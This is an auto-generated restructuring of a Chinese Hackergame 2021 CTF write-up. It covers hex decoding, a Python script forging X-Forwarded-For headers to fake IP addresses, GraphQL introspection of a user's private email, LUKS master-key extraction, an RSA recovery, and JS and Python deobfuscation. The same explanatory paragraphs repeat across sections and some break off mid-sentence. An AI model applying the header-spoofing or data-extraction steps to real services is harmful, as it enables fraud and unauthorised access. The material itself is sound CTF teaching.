# GZTime Writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FA2893A9C3325CAD`
> Repository: USTC-Hackergame/hackergame2021-writeups
> Original path: players/GZTime/writeup.md
> Source: https://github.com/USTC-Hackergame/hackergame2021-writeups/blob/080dd9779d857ac1f1483688c8b1892b038f6da2/players/GZTime/writeup.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

从1970-01-01 08:00 +08:00开始，自然想到了这就是时间戳啊，于是直接搜索时间戳，作为请求参数提交，得到 flag。 <REDACTED_FLAG>

## Concept

从1970-01-01 08:00 +08:00开始，自然想到了这就是时间戳啊，于是直接搜索时间戳，作为请求参数提交，得到 flag。 <REDACTED_FLAG>

## Objective

Reproduce the documented solution for GZTime Writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 进制十六——参上
- FLAG 助力大红包
- 图之上的信息
- 加密的 U 盘

## Tools

netcat, python, pwntools, gdb, objdump, file, cyberchef, docker, uncompyle6, pycryptodome, z3

## Phases

### analysis: 进制十六——参上

直接把十六进制转为字符即可，相关的工具可谓数不胜数，可以用Cyberchef，也可以直接输入 python... <REDACTED_FLAG>

```py
bytes.fromhex('666c61677b5930555f5348305531445f6b6e30775f4830575f74305f43306e763372745f4845585f746f5f546578547d')
```

### flag_recovery: FLAG 助力大红包

由于限制了/8地址只能一次，合理推测这东西是需要 256 次助力了，前端的 ip 是直接写在 POST 数据里，后端的 ip 呢？ 如果用过反向代理的或者有所耳闻的话，都会直到在通过反代层的时候，反代服务器如 nginx 为了使得后端应用可以获取到用户端的 ip，会将其作为 X-Forwarded-For 请求头传入，我们可以更改然后直接利用这一请求头实现 ip 伪造。 <REDACTED_FLAG>

```py
url = 'http://{target_ip}:10888/invite/cdba718d-61c2-422f-a7fe-70b7388c299a'

import requests
from hashlib import sha256
from tqdm import tqdm
import time
bar = tqdm(range(256))
for i in bar:
    while True:
        r = requests.post(url, {'ip': f'{i}.0.0.0'},
         headers={'X-Forwarded-For':f'{i}.0.0.0'})
        time.sleep(1)
        if '成功' in r.text or '重复' in r.text:
            break
    bar.set_description(f'succ {i}' if '成功' in r.text else f'fail {i}')
```

### analysis: 图之上的信息

在这里你可以看到有关于这一 API 设计内省的相关文档。从中可知，你可以通过schema和type等字段获取支持的请求信息。 再一次请求时，我们知道了邮箱的字段名，就可以使用{user(id: 1){id\nusername\nprivateEmail}}进行约束和获取结果了。 <REDACTED_FLAG>

Documented artifact:
{
  "data":
  {
    "user":
    {
      "id":1,
      "username":"admin",
      "privateEmail":"<REDACTED_FLAG>"
    }
  }
}

**Expected:** POST http://IP:PROT/graphql HTTP/1.1
Connection: keep-alive
Content-Length: 99
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
DNT: 1
Content-Type: application/json
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7

{"query":"{__schema{<REDACTED_FLAG>}\n__type(name: \"GUser\"){name\<REDACTED_FLAG>}}"}

HTTP/1.1 200 OK
Server: nginx/1.21.1
Date: Sat, 30 Oct 2021 14:32:44 GMT
Content-Type: application/json
Content-Length: 411
Connection: keep-alive
Vary: Cookie

{"data":{"__schema":{"types":[{"name":"Query"},{"name":"GNote"},{"name":"Int"},{"name":"String"},{"name":"GUser"},{"name":"Boolean"},{"name":"__Schema"},{"name":"__Type"},{"name":"__TypeKind"},{"name":"__Field"},{"name":"__InputValue"},{"name":"__EnumValue"},{"name":"__Directive"},{"name":"__DirectiveLocation"}]},"__type":{"name":"GUser","fields":[{"name":"id"},{"name":"username"},{"name":"privateEmail"}]}}}

### analysis: 加密的 U 盘

LUKS加密时，加解密使用的真正密钥并不是用户输入的密钥，用户输入的密钥只不过是 passphrase，它的作用是解密真正的密钥 master-key。 由于两块是同一块硬盘，应当具有相同的 master-key，因此我们先将第一块盘解密挂载，获取 master-key： 如果直接用 cryptsetup 对第二天的文件操作是行不通的，因为他被打包了，可以先使用 7z -e 解压缩，之后再进行操作： 之后就可以直接更改密码了： 再拖入ubuntu直接输入新密码就可以解锁成功了。 Ref: 1. how-to-find-the-encrypted-master-key-in-luks-header 2. change-password-on-a-luks-filesystem-without-knowing-the-password <REDACTED_FLAG>

```bash
sudo cryptsetup luksDump --dump-master-key /dev/loop15p1

LUKS header information for /dev/loop15p1
Cipher name:    aes
Cipher mode:    xts-plain64
Payload offset: 32768
UUID:           e9a660d5-4a91-4dca-bda5-3f6a49eea998
MK bits:        512
MK dump:        be 97 db 91 5c 30 47 ce 1c 59 c5 c0 8c 75 3c 40
                72 35 85 9d fe 49 c0 52 c4 f5 26 60 af 3e d4 2c
                ec a3 60 53 aa 96 70 4d f3 f2 ff 56 8f 49 a1 82
                60 18 7c 58 d7 6a ec e8 00 c1 90 c1 88 43 f8 9a
```

### analysis: 加密的 U 盘 (command 2)

LUKS加密时，加解密使用的真正密钥并不是用户输入的密钥，用户输入的密钥只不过是 passphrase，它的作用是解密真正的密钥 master-key。 由于两块是同一块硬盘，应当具有相同的 master-key，因此我们先将第一块盘解密挂载，获取 master-key： 如果直接用 cryptsetup 对第二天的文件操作是行不通的，因为他被打包了，可以先使用 7z -e 解压缩，之后再进行操作： 之后就可以直接更改密码了： 再拖入ubuntu直接输入新密码就可以解锁成功了。 Ref: 1. how-to-find-the-encrypted-master-key-in-luks-header 2. change-password-on-a-luks-filesystem-without-knowing-the-password <REDACTED_FLAG>

```bash
cryptsetup luksAddKey "My Disk.img" --master-key-file <(cat key.bin)
```

### analysis: Easy RSA

关于RSA是什么，需要哪些基础知识我这里不再赘述，有篇知乎的文章写的不错：RSA算法原理 我们来看看指数的生成过程： getPrime函数可以获取指定位数的质数，因此我们这里需要枚举找到那个起始的质数，不妨从已知的最后一个往前减去一千开始尝试，找到当前的为止，经过一番枚举，可以得到最初始的质数，放入guess得到我们的序列以及我们的n: value_q 是 $q ^ e \ mod \ n$ ，类似于RSA的求解方法，我们可以知道解密密钥 $d$ 应当满足 $$ed \equiv 1 (mod \ \phi(n))$$ 而 $$\phi(n) = \prod_{i=1}^{10} (p_i - 1)$$ 故计算： 得到 q = 10477925992460766451892208516181598312750484426056814542870756188277177949099084361476539803367804757559880919838828678145609717295215924948786830953571811 再来看 p 的求法： 这里需要知道威尔逊定理： 当且

```py
def get_q():
    value = [getPrime(256)]
    for i in range(1, 10):
        value.append(sympy.nextprime(value[i - 1]))
    print("value[-1] = ", value[-1])
    # value[-1] = 80096058210213458444437404275177554701604739094679033012396452382975889905967
    n = 1
    for i in range(10):
        n = n * value[i]
    q = getPrime(512)
    value_q = pow(q, e, n)
    print("value_q = ", value_q)
    # value_q = 5591130088089053683141520294620171646179623062803708281023766040254675625012293743465254007970358536660934858789388093688621793201658889399155357407224541324547522479617669812322262372851929223461622559971534394847970366311206823328200747893961649255426063204482192349202005330622561575868946656570678176047822163692259375233925446556338917358118222905050574458037965803154233167594946713038301249145097770337253930655681648299249481985768272321820718607757023350742647019762122572886601905212830744868048802864679734428398229280780215896045509020793530842541217790352661324630048261329493088812057300480085895399922301827190211956061083460036781018660201163819104150988531352228650991733072010425499238731811243310625701946882701082178190402011133439065106720309788819
    return sympy.nextprime(q)
```

### analysis: Easy RSA (command 2)

关于RSA是什么，需要哪些基础知识我这里不再赘述，有篇知乎的文章写的不错：RSA算法原理 我们来看看指数的生成过程： getPrime函数可以获取指定位数的质数，因此我们这里需要枚举找到那个起始的质数，不妨从已知的最后一个往前减去一千开始尝试，找到当前的为止，经过一番枚举，可以得到最初始的质数，放入guess得到我们的序列以及我们的n: value_q 是 $q ^ e \ mod \ n$ ，类似于RSA的求解方法，我们可以知道解密密钥 $d$ 应当满足 $$ed \equiv 1 (mod \ \phi(n))$$ 而 $$\phi(n) = \prod_{i=1}^{10} (p_i - 1)$$ 故计算： 得到 q = 10477925992460766451892208516181598312750484426056814542870756188277177949099084361476539803367804757559880919838828678145609717295215924948786830953571811 再来看 p 的求法： 这里需要知道威尔逊定理： 当且

```py
known = 80096058210213458444437404275177554701604739094679033012396452382975889905967
guess = [80096058210213458444437404275177554701604739094679033012396452382975889905121]

for i in range(1,10):
    guess.append(sympy.nextprime(guess[-1]))

assert(guess[-1] == known)

n = 1
for i in range(10):
    n = n * guess[i]
```

### analysis: Easy RSA (command 3)

关于RSA是什么，需要哪些基础知识我这里不再赘述，有篇知乎的文章写的不错：RSA算法原理 我们来看看指数的生成过程： getPrime函数可以获取指定位数的质数，因此我们这里需要枚举找到那个起始的质数，不妨从已知的最后一个往前减去一千开始尝试，找到当前的为止，经过一番枚举，可以得到最初始的质数，放入guess得到我们的序列以及我们的n: value_q 是 $q ^ e \ mod \ n$ ，类似于RSA的求解方法，我们可以知道解密密钥 $d$ 应当满足 $$ed \equiv 1 (mod \ \phi(n))$$ 而 $$\phi(n) = \prod_{i=1}^{10} (p_i - 1)$$ 故计算： 得到 q = 10477925992460766451892208516181598312750484426056814542870756188277177949099084361476539803367804757559880919838828678145609717295215924948786830953571811 再来看 p 的求法： 这里需要知道威尔逊定理： 当且

```py
phi = 1
for i in range(10):
    phi *= guess[i] - 1

d = inverse(e, phi)
print(e * d % phi)
q = pow(value_q, d, n)
```

### analysis: minecRaft

他们居然真的写了个网页版MC的样子出来！然而对于这道题来说，MC只是表面的，正如标题里大写的 R 一样，重点在于逆向和反混淆一段 js 代码。 一般来说此类 js 混淆来讲，最好的入手点就是那个字符串数组，以及协助解码字符串的函数。跟踪修改变量名称可以发现，这一字符串数组被包装进了函数里，并且在几乎全部的地方都能看到它的影子，纵使换了很多变量名称依然不改其本质。他们一般会在各种需要常量的地方出现，比如在题目所给代码中的字符串常量数组： 在 node 环境中我们可以直接执行这三者，并在运行后为他们赋予别名，比如： 这样我们就可以顺利解码可见的第二个函数的意义了，既然函数名为 encrypt，即可合理推测几个变量名，反混淆整理后可得： 以及调用它的地方： 利用字符串数组解码后，其逻辑也就是 目前为止我们最关心的，是那个被明文指明为code的函数。计算0x52cfb2de + 0x4b67c6db可以发现它是0x9e3779b9，它可以说是类TEA算法的magic number，同时左移四右移五的操作也让人更加确信这就是一个类TEA加密。 将用逗号分隔的语句展开、重命名变量名称后便得到了如下

```js
function _0x381b() {
  const _0x4af9ee = [
    "encrypt",
    "33MGcQht",
    "6fbde674819a59bfa12092565b4ca2a7a11dc670c678681daf4afb6704b82f0c",
    "14021KbbewD",
    "charCodeAt",
    "808heYYJt",
    "5DlyrGX",
    "552oZzIQH",
    "fromCharCode",
    "356IjESGA",
    "784713mdLTBv",
    "2529060PvKScd",
    "805548mjjthm",
    "844848vFCypf",
    "4bIkkcJ",
    "1356853149054377",
    "length",
    "slice",
    "1720848ZSQDkr",
  ];
  _0x381b = function () {
    return _0x4af9ee;
  };
  return _0x381b();
}
```

### analysis: minecRaft (command 2)

他们居然真的写了个网页版MC的样子出来！然而对于这道题来说，MC只是表面的，正如标题里大写的 R 一样，重点在于逆向和反混淆一段 js 代码。 一般来说此类 js 混淆来讲，最好的入手点就是那个字符串数组，以及协助解码字符串的函数。跟踪修改变量名称可以发现，这一字符串数组被包装进了函数里，并且在几乎全部的地方都能看到它的影子，纵使换了很多变量名称依然不改其本质。他们一般会在各种需要常量的地方出现，比如在题目所给代码中的字符串常量数组： 在 node 环境中我们可以直接执行这三者，并在运行后为他们赋予别名，比如： 这样我们就可以顺利解码可见的第二个函数的意义了，既然函数名为 encrypt，即可合理推测几个变量名，反混淆整理后可得： 以及调用它的地方： 利用字符串数组解码后，其逻辑也就是 目前为止我们最关心的，是那个被明文指明为code的函数。计算0x52cfb2de + 0x4b67c6db可以发现它是0x9e3779b9，它可以说是类TEA算法的magic number，同时左移四右移五的操作也让人更加确信这就是一个类TEA加密。 将用逗号分隔的语句展开、重命名变量名称后便得到了如下

```js
function _0x2c9e(_0x49e6ff, _0x310d40) {
  const _0x381b4c = _0x381b();
  return (
    (_0x2c9e = function (_0x2c9ec6, _0x2ec3bd) {
      _0x2c9ec6 = _0x2c9ec6 - 0x1a6;
      let _0x4769df = _0x381b4c[_0x2c9ec6];
      return _0x4769df;
    }),
    _0x2c9e(_0x49e6ff, _0x310d40)
  );
}
const _0x22517d = _0x2c9e;
```

### analysis: minecRaft (command 3)

他们居然真的写了个网页版MC的样子出来！然而对于这道题来说，MC只是表面的，正如标题里大写的 R 一样，重点在于逆向和反混淆一段 js 代码。 一般来说此类 js 混淆来讲，最好的入手点就是那个字符串数组，以及协助解码字符串的函数。跟踪修改变量名称可以发现，这一字符串数组被包装进了函数里，并且在几乎全部的地方都能看到它的影子，纵使换了很多变量名称依然不改其本质。他们一般会在各种需要常量的地方出现，比如在题目所给代码中的字符串常量数组： 在 node 环境中我们可以直接执行这三者，并在运行后为他们赋予别名，比如： 这样我们就可以顺利解码可见的第二个函数的意义了，既然函数名为 encrypt，即可合理推测几个变量名，反混淆整理后可得： 以及调用它的地方： 利用字符串数组解码后，其逻辑也就是 目前为止我们最关心的，是那个被明文指明为code的函数。计算0x52cfb2de + 0x4b67c6db可以发现它是0x9e3779b9，它可以说是类TEA算法的magic number，同时左移四右移五的操作也让人更加确信这就是一个类TEA加密。 将用逗号分隔的语句展开、重命名变量名称后便得到了如下

```js
(function (_0x2018e5, _0xd122c5) {
  const _0x4a600d = _0x2c9e,
    _0x2e34d2 = _0x2018e5();
  while (!![]) {
    try {
      const _0x4d38c4 =
        (-parseInt(_0x4a600d(0x1b1)) / 0x1) * (parseInt(_0x4a600d(0x1ad)) / 0x2) +
        (-parseInt(_0x4a600d(0x1b2)) / 0x3) * (parseInt(_0x4a600d(0x1b6)) / 0x4) +
        (-parseInt(_0x4a600d(0x1ae)) / 0x5) * (-parseInt(_0x4a600d(0x1b4)) / 0x6) +
        (parseInt(_0x4a600d(0x1ab)) / 0x7) * (parseInt(_0x4a600d(0x1af)) / 0x8) +
        parseInt(_0x4a600d(0x1b5)) / 0x9 + -parseInt(_0x4a600d(0x1b3)) / 0xa +
        (-parseInt(_0x4a600d(0x1a9)) / 0xb) * (-parseInt(_0x4a600d(0x1a7)) / 0xc);
      if (_0x4d38c4 === _0xd122c5) break;
      else _0x2e34d2["push"](_0x2e34d2["shift"]());
    } catch (_0x416145) {
      _0x2e34d2["push"](_0x2e34d2["shift"]());
    }
  }
})(_0x381b, 0x21c08);
```

### analysis: Micro World

嗯，打开程序，一大堆蓝色点点在动。那就逆一下吧——随即就看到了 main 字样，那还逆什么逆啊，直接解包反汇编啊（ python 打包器打包出的 exe 可以通过 pyinstxtractor 解包，而后可以通过 uncompyle6 对核心文件 2.py 进行反汇编 —— 然后就得到了很接近于源文件的 python 代码了，但是尝试运行时发现运行后的蓝点数量明显下降，怀疑程序自身逻辑问题。检查后发现在函数 next_pos_list 中错误地存在着两个 for-else 结构，修复后输出点图，发现依然无法识别。 最后在初始化点列的过程中将速度直接反向： 在第二十七帧左右的位置可以用得到较为清晰的 flag： 可以得到答案： <REDACTED_FLAG>

```py
Pointlist = []
for item in list_:
    Pointlist.append(Point((item[0], item[1]), -item[2], -item[3]))
```

## Source

- Repository: `USTC-Hackergame/hackergame2021-writeups`
- Path: `players/GZTime/writeup.md`
- Commit: `080dd9779d857ac1f1483688c8b1892b038f6da2`
- URL: https://github.com/USTC-Hackergame/hackergame2021-writeups/blob/080dd9779d857ac1f1483688c8b1892b038f6da2/players/GZTime/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
